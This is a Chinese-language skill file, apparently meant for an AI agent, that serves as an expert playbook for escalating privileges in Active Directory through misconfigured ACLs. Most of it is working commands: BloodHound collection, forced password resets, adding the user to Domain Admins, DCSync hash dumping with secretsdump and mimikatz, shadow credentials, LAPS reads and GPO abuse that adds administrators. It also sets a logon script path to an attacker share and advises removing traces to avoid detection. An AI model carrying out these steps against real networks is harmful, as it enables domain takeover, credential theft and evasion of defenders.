---
name: active-directory-acl-abuse
description: >-
  Active Directory ACL 滥用——利用配置错误的 AD 权限（含 GenericAll）。
category: system
layer: technique
tags: [technique, system, active, directory, acl]
---

# 技能：AD ACL 滥用 — 专家攻击剧本

> **加载判据**：专家级 AD ACL 滥用技术。

## 1. BLOODHOUND 枚举

### 数据收集

```bash
# SharpHound（在已加入域的 Windows 上）
SharpHound.exe -c all --outputdirectory C:\temp --zipfilename bh.zip

# bloodhound-python（在 Linux 上）
bloodhound-python -d domain.com -u user -p password -c all -dc DC01.domain.com -ns DC_IP

# 特定收集方法
SharpHound.exe -c DCOnly          # 最快 —— 仅查询 DC
SharpHound.exe -c Session         # 仅会话数据（定期运行）
SharpHound.exe -c All,GPOLocalGroup  # 包含 GPO 分析
```

### 关键 BloodHound 查询（内置）

- "查找所有域管理员"
- "从已控制主体到域管理员的最短路径"
- "查找具有 DCSync 权限的主体"
- "到无约束委派系统的最短路径"
- "查找域用户为本地管理员的计算机"
## 2. 危险 ACE 类型

| ACE | 对用户的影响 | 对组的影响 | 对计算机的影响 |
|---|---|---|---|
| **GenericAll** | 修改密码、设置 SPN、修改属性 | 添加成员 | RBCD、读取 LAPS、所有属性 |
| **GenericWrite** | 设置 SPN、修改属性、影子凭据 | 添加成员 | RBCD、影子凭据 |
| **WriteDACL** | 授予自己任意权限 | 同上 | 同上 |
| **WriteOwner** | 取得所有权 → 然后 WriteDACL | 同上 | 同上 |
| **ForceChangePassword** | 在不知道旧密码的情况下重置密码 | 不适用 | 不适用 |
| **AddMember** | 不适用 | 将自己/他人加入组 | 不适用 |
| **AllExtendedRights** | 强制修改密码、读取 LAPS | 不适用 | 读取 LAPS、BitLocker 密钥 |
| **ReadLAPSPassword** | 不适用 | 不适用 | 读取本地管理员密码 |
| **WriteSPN** | 设置 SPN → 定向 kerberoast | 不适用 | 不适用 |
## 3. 针对具体 ACE 的利用

### 用户对象上的 GenericAll

```powershell
# 选项 1：强制修改密码
net user targetuser NewP@ss123 /domain

# 选项 2：定向 Kerberoasting
Set-DomainObject -Identity targetuser -Set @{serviceprincipalname='fake/svc'}
# → Kerberoast，然后清除 SPN

# 选项 3：影子凭据
Whisker.exe add /target:targetuser /domain:domain.com /dc:DC01

# 选项 4：设置登录脚本
Set-DomainObject -Identity targetuser -Set @{scriptpath='\\attacker\share\evil.ps1'}
```

### 计算机对象上的 GenericAll / GenericWrite

```bash
# RBCD 攻击
rbcd.py -delegate-from 'CONTROLLED$' -delegate-to 'TARGET$' -action write DOMAIN/user:pass -dc-ip DC

# 计算机上的影子凭据
pywhisker.py -d domain.com -u user -p pass --target 'TARGET$' --action add --dc-ip DC
```

### WriteDACL

```powershell
# 授予自己 DCSync 权限
Add-DomainObjectAcl -TargetIdentity "DC=domain,DC=com" -PrincipalIdentity lowpriv -Rights DCSync

# Impacket
dacledit.py -action write -rights DCSync -principal lowpriv -target-dn "DC=domain,DC=com" DOMAIN/lowpriv:pass -dc-ip DC
```

### WriteOwner

```powershell
# 步骤 1：取得所有权
Set-DomainObjectOwner -Identity targetuser -OwnerIdentity lowpriv

# 步骤 2：授予自己 WriteDACL（作为所有者）
Add-DomainObjectAcl -TargetIdentity targetuser -PrincipalIdentity lowpriv -Rights All

# 步骤 3：现在按 GenericAll 利用
```

### ForceChangePassword

```bash
# Impacket
rpcclient -U 'DOMAIN/attacker%pass' DC01 -c "setuserinfo2 targetuser 23 'NewP@ss123!'"

# PowerView
Set-DomainUserPassword -Identity targetuser -AccountPassword (ConvertTo-SecureString 'NewP@ss123!' -AsPlainText -Force)

# net rpc
net rpc password targetuser 'NewP@ss123!' -U DOMAIN/attacker%pass -S DC01
```

### 向组添加成员

```powershell
# 将自己加入特权组
Add-DomainGroupMember -Identity "Domain Admins" -Members lowpriv

# Impacket
net rpc group addmem "Domain Admins" lowpriv -U DOMAIN/attacker%pass -S DC01
```## 4. DCSYNC 攻击

### 前置条件

主体需要在域对象上**同时**具备以下两项复制权限：

- `DS-Replication-Get-Changes`（GUID：`1131f6aa-9c07-11d1-f79f-00c04fc2dcd2`）
- `DS-Replication-Get-Changes-All`（GUID：`1131f6ad-9c07-11d1-f79f-00c04fc2dcd2`）

### 执行

```bash
# Impacket —— dump 所有哈希
secretsdump.py DOMAIN/user:password@DC01 -just-dc

# 仅特定账户
secretsdump.py DOMAIN/user:password@DC01 -just-dc-user krbtgt

# Mimikatz
lsadump::dcsync /domain:domain.com /user:krbtgt
lsadump::dcsync /domain:domain.com /all /csv

# 带 Kerberos 认证的 Impacket
export KRB5CCNAME=admin.ccache
secretsdump.py -k -no-pass DC01.domain.com -just-dc
```

### 默认谁拥有 DCSync 权限？

- Domain Admins
- Enterprise Admins
- Domain Controllers 组
- `BUILTIN\Administrators`（在域对象上）
## 5. 影子凭据

### 攻击流程

在目标上写入 `msDS-KeyCredentialLink` → 生成证书 → 通过 PKINIT 认证。

```bash
# pyWhisker（Linux）
pywhisker.py -d domain.com -u attacker -p pass --target victim --action add --dc-ip DC01
# 输出：DeviceID 和 PFX 文件

# 用证书认证
gettgtpkinit.py -cert-pfx victim.pfx -pfx-pass RANDOM_PASS domain.com/victim victim.ccache
export KRB5CCNAME=victim.ccache

# 从 TGT 提取 NT 哈希（用于 pass-the-hash）
getnthash.py -key AS_REP_KEY domain.com/victim
```

```powershell
# Whisker（Windows）
Whisker.exe add /target:victim /domain:domain.com /dc:DC01.domain.com
# → 提供获取 TGT 的 Rubeus 命令
Rubeus.exe asktgt /user:victim /certificate:CERT_B64 /password:PASS /ptt
```

**清理**：移除添加的 key credential 以避免被检测。
## 6. LAPS 密码读取

```powershell
# PowerView
Get-DomainComputer -Identity TARGET -Properties ms-Mcs-AdmPwd,ms-Mcs-AdmPwdExpirationTime

# AD Module
Get-ADComputer -Identity TARGET -Properties ms-Mcs-AdmPwd | Select-Object ms-Mcs-AdmPwd

# LAPS v2（Windows LAPS）
Get-LapsADPassword -Identity TARGET -AsPlainText

# CrackMapExec
crackmapexec ldap DC01 -u user -p pass --module laps
```## 7. GPO 滥用

### 识别可写的 GPO

```powershell
# PowerView —— 查找你拥有写权限的 GPO
Get-DomainGPO | Get-DomainObjectAcl -ResolveGUIDs | Where-Object {
    ($_.ActiveDirectoryRights -match 'WriteProperty|GenericAll|GenericWrite') -and
    ($_.SecurityIdentifier -match 'YOUR_SID')
}
```

### 通过 SharpGPOAbuse 利用

```cmd
# 通过 GPO 添加本地管理员
SharpGPOAbuse.exe --AddLocalAdmin --UserAccount lowpriv --GPOName "Vulnerable GPO"

# 通过 GPO 添加计划任务
SharpGPOAbuse.exe --AddComputerTask --TaskName "Update" --Author DOMAIN\admin --Command "cmd.exe" --Arguments "/c net localgroup administrators lowpriv /add" --GPOName "Vulnerable GPO"

# 添加启动脚本
SharpGPOAbuse.exe --AddComputerScript --ScriptName "evil.bat" --ScriptContents "net localgroup administrators lowpriv /add" --GPOName "Vulnerable GPO"
```

```bash
# pyGPOAbuse（Linux）
pygpoabuse.py DOMAIN/user:pass -gpo-id "GPO_GUID" -command "net localgroup administrators lowpriv /add" -dc-ip DC01
```## 8. ACL 攻击决策树

```
拥有域用户访问权限 —— 想通过 ACL 提权
│
├── 运行 BloodHound → 分析到 DA 的最短路径
│   └── 上传数据 → "从已控制主体到域管理员的最短路径"
│
├── 用户对象上有直接 ACL？
│   ├── GenericAll → 强制修改密码、影子凭据或定向 kerberoast（§3）
│   ├── GenericWrite → 影子凭据或设置 SPN（§3/§5）
│   ├── ForceChangePassword → 直接重置密码（§3）
│   ├── WriteDACL → 授予自己 GenericAll，然后利用（§3）
│   └── WriteOwner → 取得所有权 → WriteDACL → GenericAll（§3）
│
├── 组上有 ACL？
│   ├── AddMember / GenericAll → 将自己加入特权组（§3）
│   └── WriteDACL → 授予 AddMember，然后加入自己
│
├── 计算机对象上有 ACL？
│   ├── GenericAll/GenericWrite → RBCD 攻击（§3）
│   ├── AllExtendedRights → 读取 LAPS 密码（§6）
│   └── GenericWrite → 机器上的影子凭据（§5）
│
├── 域对象上有 ACL？
│   ├── WriteDACL → 授予自己 DCSync 权限（§4）
│   └── 已有复制权限？ → 直接 DCSync（§4）
│
├── 链接到特权 OU 的 GPO 上有 ACL？
│   └── 写权限 → 通过 GPO 添加管理员 / 计划任务（§7）
│
└── 复杂的多跳链？
    └── 加载 BLOODHOUND_PATHS.md 查看 Cypher 查询与链分析
```
